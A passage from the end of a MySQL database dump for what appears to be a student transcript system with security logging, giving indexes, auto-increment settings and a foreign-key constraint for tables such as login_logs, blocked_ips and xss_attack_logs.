  ADD KEY `idx_ip` (`ip_address`),
  ADD KEY `idx_timestamp` (`timestamp`),
  ADD KEY `idx_risk` (`risk_level`),
  ADD KEY `idx_attack_type` (`attack_type`),
  ADD KEY `idx_user_id` (`user_id`),
  ADD KEY `idx_false_positive` (`false_positive`);

--
-- Indexes for table `xss_monitoring_settings`
--
ALTER TABLE `xss_monitoring_settings`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `setting_name` (`setting_name`);

--
-- AUTO_INCREMENT for dumped tables
--

--
-- AUTO_INCREMENT for table `admin`
--
ALTER TABLE `admin`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=2;

--
-- AUTO_INCREMENT for table `blocked_ips`
--
ALTER TABLE `blocked_ips`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT;

--
-- AUTO_INCREMENT for table `login_logs`
--
ALTER TABLE `login_logs`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=68;

--
-- AUTO_INCREMENT for table `rate_limiting`
--
ALTER TABLE `rate_limiting`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=5;

--
-- AUTO_INCREMENT for table `transkrip`
--
ALTER TABLE `transkrip`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=3;

--
-- AUTO_INCREMENT for table `two_factor_access_tokens`
--
ALTER TABLE `two_factor_access_tokens`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=33;

--
-- AUTO_INCREMENT for table `xss_attack_logs`
--
ALTER TABLE `xss_attack_logs`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=43;

--
-- AUTO_INCREMENT for table `xss_monitoring_settings`
--
ALTER TABLE `xss_monitoring_settings`
  MODIFY `id` int(11) NOT NULL AUTO_INCREMENT, AUTO_INCREMENT=37;

--
-- Constraints for dumped tables
--

--
-- Constraints for table `transkrip`
--
ALTER TABLE `transkrip`
  ADD CONSTRAINT `transkrip_ibfk_1` FOREIGN KEY (`nim`) REFERENCES `mahasiswa` (`nim`) ON DELETE CASCADE ON UPDATE CASCADE;
COMMIT;

/*!40101 SET CHARACTER_SET_CLIENT=@OLD_CHARACTER_SET_CLIENT */;
/*!40101 SET CHARACTER_SET_RESULTS=@OLD_CHARACTER_SET_RESULTS */;
/*!40101 SET COLLATION_CONNECTION=@OLD_COLLATION_CONNECTION */;
